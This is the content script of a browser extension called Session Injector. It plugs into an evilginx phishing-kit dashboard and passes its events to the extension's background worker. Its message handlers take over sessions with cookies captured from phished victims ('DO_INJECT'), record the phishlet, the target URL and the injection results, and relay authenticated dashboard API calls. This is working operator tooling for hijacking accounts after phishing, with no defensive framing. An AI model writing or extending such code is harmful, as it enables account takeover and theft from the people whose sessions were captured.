// Session Injector - content script.
// Runs on pages that identify as an evilginx dashboard (the operator control
// panel and the per-server dashboard both use data-app="ctrl-panel") and bridges
// dashboard events to the background worker.
//
// The extension context can be invalidated at any time (extension reloaded or
// updated) which makes chrome.runtime null and turns every call into a console
// error. Everything here goes through guards so that is silent.

(function () {
  if (!document.body || document.body.dataset.app !== 'ctrl-panel') return;

  function alive() {
    try { return !!(chrome && chrome.runtime && chrome.runtime.id); } catch (e) { return false; }
  }
  function gone() { try { document.dispatchEvent(new CustomEvent('ext-gone')); } catch (e) { } }
  function send(msg, cb) {
    if (!alive()) { gone(); if (cb) cb(null); return; }
    try {
      chrome.runtime.sendMessage(msg, function (r) {
        // reading lastError suppresses "Unchecked runtime.lastError"
        var err = null;
        try { err = chrome.runtime && chrome.runtime.lastError; } catch (e) { err = e; }
        if (err) gone();
        if (cb) cb(err ? null : r);
      });
    } catch (e) { gone(); if (cb) cb(null); }
  }
  function store(obj) {
    if (!alive()) return;
    try { chrome.storage.local.set(obj, function () { void (chrome.runtime && chrome.runtime.lastError); }); } catch (e) { /* gone */ }
  }

  window.__ctrlExtension = true;
  document.dispatchEvent(new CustomEvent('ext-ready'));
  store({ dashboardConnected: true, dashboardUrl: window.location.origin });
  send({ action: 'dashboard', url: window.location.origin });

  // Same-origin API fetch for the popup's live-link controls. The dashboard
  // page already has the operator's session cookie, so the extension never
  // needs to store the dashboard password for this path.
  if (chrome.runtime && chrome.runtime.onMessage) {
    try {
      chrome.runtime.onMessage.addListener(function (msg, sender, sendResponse) {
        if (!msg || msg.type !== 'SI_FETCH') return false;
        var p = String(msg.path || '');
        if (p.indexOf('/api/') !== 0) { sendResponse({ error: 'bad path' }); return false; }
        if (!alive()) { sendResponse({ error: 'extension context gone' }); return false; }
        fetch(p, { credentials: 'include', headers: { Accept: 'application/json' } })
          .then(function (r) {
            return r.text().then(function (text) {
              var data = null;
              try { data = JSON.parse(text); } catch (e) { data = text; }
              sendResponse({ status: r.status, data: data });
            });
          })
          .catch(function (e) { sendResponse({ error: String((e && e.message) || e) }); });
        return true;
      });
    } catch (e) { /* context already gone */ }
  }

  // A refreshed content script (or a re-injected one) re-announces itself.
  if (window.__ctrlExtBound) {
    // already bound: just re-signal
  } else {
    window.__ctrlExtBound = true;

    window.addEventListener('unload', function () { store({ dashboardConnected: false }); });

    window.addEventListener('message', function (event) {
      if (event.source !== window || !event.data) return;
      var m = event.data;

      // Take over a session (payload already carries the cookies).
      if (m.type === 'DO_INJECT') {
        send({ action: 'inject', payload: m.payload, mode: m.mode }, function (res) {
          res = res || {};
          store({
            lastInject: {
              sessionId: m.payload && m.payload.session_id,
              phishlet: m.payload && m.payload.phishlet,
              count: res.success || 0,
              failed: res.failed || 0,
              where: res.where || '',
              error: res.error || '',
              targetUrl: m.payload && m.payload.target_url,
              time: Date.now(),
            },
          });
          window.dispatchEvent(new CustomEvent('inject-result', { detail: res }));
        });
      }

      // Dashboard tells us which row is selected.
      if (m.type === 'SESSION_SELECT') store({ currentSession: m.payload });

      // Dashboard asks what the extension is set to, so it can mark the default.
      if (m.type === 'EXT_QUERY') {
        send({ action: 'state' }, function (r) {
          var st = (r && r.settings) || {};
          var host = (r && r.host) || {};
          window.dispatchEvent(new CustomEvent('ext-state', { detail: { mode: st.mode || '', canProfile: !!host.canProfile } }));
        });
      }

      // Dashboard pushed its session list: feeds the badge and auto-open.
      if (m.type === 'SESSIONS') send({ action: 'sessions', list: m.payload || [] });

      // Dashboard pushed its saved live links: the popup can transfer them
      // without needing session history to still exist.
      if (m.type === 'LINKS') send({ action: 'links', links: m.payload || [] });
    });
  }
})();
